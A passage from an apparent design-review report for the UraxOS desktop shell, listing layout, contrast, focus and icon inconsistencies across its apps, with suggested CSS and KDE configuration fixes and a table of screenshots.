   - The clock reads "13:2" because the badge sits on the last digit.
   - Cause: the design's `.pdot`, line 285 (`position:absolute;top:6px;right:4px`), inside `.ptr.ck`.
   - Fix: `.ptr.ck .pdot{position:static;order:-1;margin-right:2px}`, or `.ptr.ck{padding-right:30px}`.

2. **Plain Chromium scrollbars, grey with arrow buttons.**
   - Seen in the Settings sidebar (`.psen`) and the Store. Still open from screenshot 02.
   - The design hides scrollbars only in #sl, #sc, #gbody and #lbody.
   - Fix: add this to the CSS in host-win.js and host-pc.js:
     `::-webkit-scrollbar{width:10px;height:10px}::-webkit-scrollbar-button{display:none}::-webkit-scrollbar-track{background:transparent}::-webkit-scrollbar-thumb{background:rgba(232,241,251,.18);border-radius:5px;border:2px solid transparent;background-clip:padding-box}`

3. **Controls in the same window have different heights.**

   | Control | Height |
   |---|---|
   | Settings search `.pses` (line 372) | 31px |
   | `.uxbtn` | 34px |
   | Files toolbar buttons `.fxt button` (line 324) | 38px |
   | `.uxin` | 40px |
   | Files search `.fxs` (line 326) | 43px |
   | Files address bar `.fxa` (line 325) | 46px |
   | `.bt` (End task, Install) | 46px |

   - Fix: inputs and the address bar `height:40px`; toolbar icon buttons 36px; main `.bt` buttons inside windows `min-height:40px`; `.uxbtn{min-height:36px}` so the panels match.

4. **Side-menu items are a different size in every app.**

   | App | Item height / text size |
   |---|---|
   | Settings `.psei` (line 373) | 45px / 16px |
   | Files sidebar | 46px / 16px |
   | Task Manager `.ptni` (line 364) | 49px / 15px |
   | Store `.pstc` (line 357) | 50px / 16px, no icons |

   - Fix: give them all `min-height:48px;font-size:16px;padding:0 12px;gap:12px`, and add icons to the Store categories.

5. **The Task Manager table is smaller than the 16/48 standard (screenshot 06).**
   - Now: `.ptr2` (line 366) has 14px text in 40px rows, the "Apps (2)" headers are 14px blue, and process icons (`.pai.xs`) are 24px.
   - Fix: `.ptr2{font-size:16px;min-height:48px;padding:0 12px}`, 15px headers, and real app icons at 32px.
   - Processes and Performance share the same bar-chart icon ('task').
   - The Name column is 529px of mostly empty space. Fix: `grid-template-columns:minmax(0,1fr) 120px 140px 100px 120px` with `max-width:1100px`.

6. **App icon styles are mixed.**
   - Start shows 3D PNG icons for 7 apps, but flat gradient tiles for Terminal, Text Editor, Calculator and Photos. Cause: `UXICON` in host-pc.js:51 has no entries for `term`, `notes`, `calc` or `photos`.
   - KDE (window title bars, Alt+Tab) shows Breeze's own icons for those apps: uraxos-calc.desktop uses `Icon=accessories-calculator`, uraxos-notes uses `accessories-text-editor`, and uraxos-photos uses `image-viewer`.
   - Fix: add `uraxos-terminal`, `uraxos-notes`, `uraxos-calc` and `uraxos-photos` PNGs in hicolor 48/64/128/256, map them in `UXICON`, and set `Icon=uraxos-*` in the .desktop files.
   - Line icons: the 28px flat icons in Files and on the taskbar's Start/Search/Task View sit next to 36px 3D tiles. That is acceptable for system icons.
   - File-type icons at 52px look thin. Use `stroke-width:1.75` with a soft tile behind them.

7. **KDE apps will still look like plain Breeze.**
   - Theme: kdeglobals sets `LookAndFeelPackage=org.kde.breezedark.desktop`, and kwinrc uses the standard Breeze window frame.
   - Font: `font=Cairo,10` is about 13.3px, against 15–16px in the shell. Fix:
     - `font`, `toolBarFont` and `menuFont` → `Cairo,11,...,500` (about 14.7px)
     - `[WM] activeFont` → `Cairo,11,...,700`
     - `smallestReadableFont` → `Cairo,9`
   - Contrast in Urax.colors is fine: muted text #9FB3C8 on #0F1729 is 8.3:1, and selected #0B1220 on #4FB3F6 is 8.1:1.
   - No icon theme is set, so the Dolphin and Konsole toolbars keep Breeze icons.

8. **Corner radii don't match.**
   - The tokens are 10px for panels and 6px for controls, but:
     - taskbar `.ptb`/`.ptr`: 8px (lines 282, 284)
     - Start tiles `.psi`: 8px (line 293)
     - Store cards `.psta`: 8px
     - `.ptr2`: 4px
     - Start search `.psq`: a 24px pill (line 289), while every other search box is 6px
   - Fix: 6px for controls, 10px for cards, and `.psq{border-radius:6px}`.

9. **Page titles have no shared size.**
   - Settings H2: 38px "Urax Display", all capitals (screenshot 07).
   - Task Manager title: 20px Cairo 700.
   - Files and Store: no title.
   - Fix: one window title style, 28px / 700 Cairo, used in every window or in none.

10. **Focus is missing or can't be seen.**
    - Problems:
      - There is no `:focus-visible` rule anywhere, and 15 `outline:none` rules.
      - `.uxin` and `.fxs input` have no focus style.
      - The `.uxrow.click:hover` tint (rgba(79,179,246,.08)) is only 1.14:1 against the panel, invisible with the controller cursor.
    - Fixes:
      - `.uxrow.click:hover,.uxrow.click:focus-visible{background:rgba(79,179,246,.16);box-shadow:inset 0 0 0 2px #4FB3F6}`
      - `.uxin:focus{border-color:#4FB3F6;outline:0}`
      - in host-common.js: `:focus-visible{outline:2px solid #4FB3F6;outline-offset:2px}`

11. **Some text is too small or too faint.**
    - Disabled toolbar icons at opacity .35 measure 2.97:1, and "End task" at opacity .4 measures 3.25:1. Raise both to `.5`.
    - Store and Settings `<small>` text is 13px. Raise it to 14px.
    - Files Properties (`.uxprops`, host-files.js:17) is 22px, the console size, inside a PC window. Use 16px with a 120px label column.

12. **Calculator opens maximized.**
    - Cause: host-win.js:48 calls `pcMax` for every window.
    - Result: keys stretch to 291x58 (5:1) under 342px of empty display (also in screenshot 03).
    - Fix: guard `pcMax` with `if (NAME !== 'calc' && NAME !== 'photos')`, and give these windows a fixed 420x640.
    - Also: the 1/x key uses the digit style (`.n`).

13. **The Start menu is mostly empty.**
    - It is 762x822 with only two rows of pins. Recommended is hidden by host-pc.js:19 (`.psrc:empty`), so about 400px of empty glass remains.
    - Fix: `#pcstart{height:auto;max-height:822px}`, or let `.psbody` size to its content.

14. **Profile picker (screenshot 09).**
    - Background: plain black #000 with no wallpaper, while PC Mode uses urax-default.png. Fix: `#boot{background:#000 url(/usr/share/uraxos/wallpapers/urax-default.png) center/cover}` with a 60% dark overlay.
    - Long names: cut to "Sara Abdulra…" by `.un` at line 79 (`max-width:190px;white-space:nowrap`). Fix: `white-space:normal;-webkit-line-clamp:2;display:-webkit-box;-webkit-box-orient:vertical;max-width:220px`.
    - Hint: "← → Move • Enter Select" shows keyboard keys only. Show controller button icons, as Console Mode does.

15. **Desktop icon names are hard to read over the bright streaks in the wallpaper.**
    - White text on about #89AAD0 measures 2.4:1 before the shadow (real VM).
    - Fix: `.pdl{text-shadow:0 0 2px #000,0 1px 6px rgba(0,0,0,.9)}` (line 269).

16. **Console home with no games (screenshot 10).**
    - Only the empty "App Library" item shows, and nothing points to a next step. Add an empty-state card, "Add games — open Store / Steam", as a focusable `.bt`.
    - Replace the jargon hint "Hold for MQM" with "Hold: Media Menu".

### Screenshots (in this folder)

| File | Shows |
|---|---|
| [01-files-window-label-wrap.jpg](01-files-window-label-wrap.jpg) | Files window, wrapping labels |
| [02-settings-stock-scrollbar.jpg](02-settings-stock-scrollbar.jpg) | Settings, plain Chromium scrollbar |
| [03-calc-maximized-1x-key.jpg](03-calc-maximized-1x-key.jpg) | Calculator opened maximized, 1/x key |
| [04-photos-empty-state.jpg](04-photos-empty-state.jpg) | Photos, empty state |
| [05-files-toolbar-heights.jpg](05-files-toolbar-heights.jpg) | Files toolbar, mixed heights |
| [06-taskmgr-row-scale.jpg](06-taskmgr-row-scale.jpg) | Task Manager row size |
| [07-settings-heading-scrollbar.jpg](07-settings-heading-scrollbar.jpg) | Settings heading and scrollbar |
| [08-vm-pc-desktop-tray.png](08-vm-pc-desktop-tray.png) | Real VM, badge over the clock |
| [09-greeter-black-truncation.jpg](09-greeter-black-truncation.jpg) | Profile picker, black background, cut-off name |
| [10-console-home-empty.jpg](10-console-home-empty.jpg) | Console home with no games |

---
